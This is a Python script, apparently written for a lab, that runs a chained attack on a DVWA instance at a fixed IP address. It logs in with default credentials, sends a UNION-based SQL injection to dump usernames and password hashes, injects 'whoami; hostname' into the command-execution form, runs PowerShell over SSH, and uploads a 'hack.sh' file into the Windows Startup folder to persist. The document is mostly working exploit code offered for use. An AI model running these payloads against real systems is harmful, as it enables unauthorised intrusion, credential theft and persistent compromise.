import requests
import paramiko
import re

dvwa = "http://100.116.182.91" # Possibly add a port number to the end
#dvwa = "http://127.0.0.1:42001"
session = requests.Session()

def attackchain(): 
    session.cookies.set("security", "low")
    print("Logging in and capturing token")
    login()
    print("Commiting SQLi attack")
    SQLi()
    print("Commiting cmdi attack")
    cmdi()
    print("Commiting pshell attack")
    pshell()
    print("Commiting startup attack")
    startup()


def login():
    url = f"{dvwa}/login.php"
    
    token = capture(url)
    if not token:
        print("Failed to capture token\n")
        
    payload = {
        "username": "admin",
        "password": "password",
        "Login": "Login",
        "user_token": token
    }
    
    response = session.post(url, data = payload)
    if "Welcome to" in response.text:
        print("Successfully logged into DVWA.\n")
    else:
        print("Login failed\n")

def capture(url):
    try:
        response = session.get(url)
        token = re.search(r"name=['\"]user_token['\"] \s*value=['\"](.*?)['\"]", response.text)
        if token:
            return token.group(1)
    except Exception as e:
        print(f"Token evaded capture because {e}")
    return None

def SQLi():
    url = f"{dvwa}/vulnerabilities/sqli/"

    token = capture(url)
    
    payload = {
        "id": "1 'UNION SELECT user, password FROM users#", # if this doesn't work try... "' UNION SELECT "text1","text2";-- -&Submit=Submit"
        "Submit": "Submit"
    }
    
    response = session.post(url, data = payload)
    results = re.findall(r"<pre[^>]*>(.*?)</pre>", response.text, re.DOTALL)

    for i, result in enumerate(results, 1):
        result = result.replace("<br />", "\n")
        result = re.sub(r"<.*?>", "", result)
        print(result.strip() + "\n")

def cmdi():
    url = f"{dvwa}/vulnerabilities/exec/"
    
    payload = {
        "ip": "127.0.0.1 ; whoami; hostname;",
        "Submit": "Submit"
    }
    
    response = session.post(url, data=payload)
    result = re.search(r"<pre>(.*?)</pre>", response.text, re.DOTALL)
    print(result.group(1).strip() + "\n")

def pshell():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(hostname = "100.116.182.91", username = "admin", password = "password")
    stdin, stdout, stderr = client.exec_command("powershell.exe -Command Get-Process")
    print(stdout.read().decode())
    client.close()

def startup():
    attackPath = "/home/kali/Desktop/hack.sh"
    transport = paramiko.Transport(("100.116.182.91", 22))
    transport.connect(username = "admin", password = "password")
    with paramiko.SFTPClient.from_transport(transport) as sftp:
        sftp.put(attackPath, "C:/ProgramData/Microsoft/Windows/Start Menu/Programs/Startup/hack.sh")
    transport.close()
    
attackchain()